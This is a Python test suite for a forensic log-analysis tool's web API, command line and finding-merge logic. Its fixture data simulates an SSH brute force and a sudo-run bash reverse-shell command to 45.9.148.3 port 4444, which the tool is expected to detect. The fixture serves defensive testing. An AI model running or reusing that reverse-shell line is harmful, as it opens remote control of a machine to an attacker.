import os, shutil, sys, tempfile, time, unittest, unittest.mock, zipfile
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import forensics_master_FINAL as M
from ufir import combine

AUTH = "\n".join([f"Jan  4 10:{i//60:02}:{i%60:02} h sshd[1]: Failed password for root from 45.9.148.3 port 5 ssh2" for i in range(60)] + [
    "Jan  4 10:02:00 h sshd[1]: Accepted password for root from 45.9.148.3 port 5 ssh2", "Jan  4 10:03:00 h sudo[9]: b : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/bash -c bash -i >& /dev/tcp/45.9.148.3/4444 0>&1"]) + "\n"

class Web(unittest.TestCase):
    def setUp(self): self.c = M.app.test_client(); self.d = tempfile.mkdtemp(); self.addCleanup(shutil.rmtree, self.d)
    def put(self, rel, text):
        p = os.path.join(self.d, "ev", rel); os.makedirs(os.path.dirname(p), exist_ok=True); open(p, "w").write(text)
    def go(self, ev, **k):
        """Run one analysis through the web API and wait for its report. The slow detailed engines are replaced by the test."""
        j = self.c.post("/api/run", json=dict(evidence=ev, output=os.path.join(self.d, "out"), **k)).get_json()["job_id"]; job = M.JOBS[j]
        for _ in range(300):
            if job["status"] in ("error", "stopped") or (job.get("analyses") or {}).get("full", {}).get("state") in ("done", "error"): break
            time.sleep(.1)
        return job, (job.get("analyses") or {}).get("full", {})
    def swap(self, name, f): old = getattr(M, name); setattr(M, name, f); self.addCleanup(setattr, M, name, old)

    def test_other_sites_are_refused(self):
        self.assertEqual(self.c.get("/").status_code, 200)
        self.assertEqual(self.c.get("/", headers={"Host": "evil.example"}).status_code, 403)
        self.assertEqual(self.c.post("/api/run", json={}, headers={"Origin": "http://evil.example"}).status_code, 403)
        self.assertEqual(self.c.get("/api/jobs", headers={"Sec-Fetch-Site": "cross-site"}).status_code, 403)
        self.assertEqual(self.c.post("/api/run", json={}, headers={"Origin": "http://localhost"}).status_code, 400)
    def test_one_analysis_page(self):
        self.assertNotIn(b"/universal", self.c.get("/").data); self.assertEqual(self.c.get("/universal").status_code, 404)
    def test_zip_is_recognised_and_both_results_share_one_report(self):
        self.put("files/var/log/auth.log", AUTH); z = os.path.join(self.d, "e.zip"); seen = []
        with zipfile.ZipFile(z, "w") as f: f.write(os.path.join(self.d, "ev/files/var/log/auth.log"), "files/var/log/auth.log")
        def lin(argv):
            seen.append(argv[1]); M.uni_dump_results({"critical": [{"severity": "CRITICAL", "source": "MARKER", "desc": "Detailed engine finding", "data": {"x": "1"}}], "high": [], "medium": []}, argv[3])
        self.swap("lin_main", lin); job, a = self.go(z)
        self.assertEqual((job["os_type"], a.get("state")), ("linux", "done"), job["log"][-8:]); self.assertTrue(os.path.isdir(seen[0]))
        h = open(a["html"]).read()
        for w in ("Detailed engine finding", "Reverse shell", "Likely entry point", "45.9.148.3"): self.assertIn(w, h)
    def test_esxi_needs_no_detailed_step(self):
        self.put("meta.json", '{"os":"esxi","host":"esx1"}'); self.put("files/var/log/auth.log", AUTH)
        for n in ("win_main", "lin_main", "mac_main"): self.swap(n, lambda *_: self.fail("detailed engine started"))
        job, a = self.go(os.path.join(self.d, "ev")); self.assertEqual((job["os_type"], a.get("state")), ("esxi", "done"), job["log"][-8:]); self.assertIn("esx1", open(a["html"]).read())
    def test_quick_result_survives_a_crash(self):
        self.put("files/var/log/auth.log", AUTH)
        def boom(_): raise ValueError("broken")
        self.swap("lin_main", boom); job, a = self.go(os.path.join(self.d, "ev")); h = open(a["html"]).read()
        self.assertIn("Reverse shell", h); self.assertIn("may be incomplete", h)
    def test_quick_report_is_readable_during_the_detailed_step(self):
        self.put("files/var/log/auth.log", AUTH); seen = []
        def lin(argv):
            j = self.c.get("/api/reporting").get_json()["jobs"]; j = [x for x in j if x["output_dir"] == argv[3]][0]; a = j["analyses"][0]
            seen.append((j["status"], a["id"], b"Reverse shell" in self.c.get(f"/api/analysis/{j['id']}/{a['id']}/html").data, os.path.exists(argv[3] + "/report_data.json")))
        self.swap("lin_main", lin); job, a = self.go(os.path.join(self.d, "ev"))
        self.assertEqual(seen, [("running", "quick", True, False)]); self.assertEqual(list(job["analyses"]), ["full"]); self.assertNotIn("still running", open(a["html"]).read())
    def test_command_line_writes_the_same_report(self):
        import contextlib, io, ufir as _; import importlib.util as u
        s = u.spec_from_file_location("cli", os.path.join(os.path.dirname(M.__file__), "ufir.py")); cli = u.module_from_spec(s); s.loader.exec_module(cli)
        self.put("meta.json", '{"os":"esxi","host":"esx1"}'); self.put("files/var/log/auth.log", AUTH); out = os.path.join(self.d, "r"); old = os.getcwd(); self.addCleanup(os.chdir, old); o = io.StringIO()
        with contextlib.redirect_stdout(o), unittest.mock.patch.object(sys, "__stdout__", o): cli.main(["analyze", os.path.join(self.d, "ev"), "--report-dir", out, "--case", "X", "--analyst", "Asha"])
        h = open(os.path.join(out, "X_report.html")).read(); self.assertIn("Asha", h); self.assertIn("Reverse shell", h); self.assertIn("Overall risk: CRITICAL", o.getvalue())
    def test_missing_path(self): self.assertEqual(self.go("/no/such/path")[0]["status"], "error")

class Merge(unittest.TestCase):
    def q(self, **k):
        f = dict(rule="r", cat="c", title="Password guessing", detail="60 failures", count=60, mitre="", srcs=["a"], severity="High", first="2026-01-04T10:00:00+05:30", last="2026-01-04T10:00:59+05:30", ips=["45.9.148.3"])
        return dict(os="linux", host="h", files=1, verdict="v", gaps=[], notes=[], iocs=[], entry=None, findings=[{**f, **k}])
    def main(self, sev="high", **k): return {sev: [{"source": "BRUTE_FORCE", "desc": "Brute force", "ts": "", "data": "ip=45.9.148.3", **k}]}
    def test_same_event_counts_once(self):
        d = combine.merge(self.main(), self.q()); self.assertEqual((len(d["high"]), d["quick"]["both"]), (1, 1))
    def test_other_address_or_lower_severity_is_kept(self):
        self.assertEqual(len(combine.merge(self.main(data="ip=9.9.9.9"), self.q())["high"]), 2)
        self.assertEqual(len(combine.merge(self.main("medium"), self.q())["high"]), 1)
    def test_successful_logon_is_not_hidden_by_the_brute_force(self):
        self.assertEqual(len(combine.merge(self.main("critical"), self.q(title="Successful logon after password guessing"))["high"]), 1)
    def test_untimed_reverse_shell_counts_once(self):
        d = combine.merge({"critical": [{"source": "SUDO", "desc": "Bash reverse shell", "ts": "", "data": ""}]}, self.q(title="Reverse shell", severity="Critical", ips=[])); self.assertEqual(len(d["critical"]), 1)
    def test_windows_times_are_utc(self):
        self.assertEqual(combine.merge({}, {**self.q(), "os": "windows"})["high"][0]["ts"], "2026-01-04 04:30:00")
if __name__ == "__main__": unittest.main()
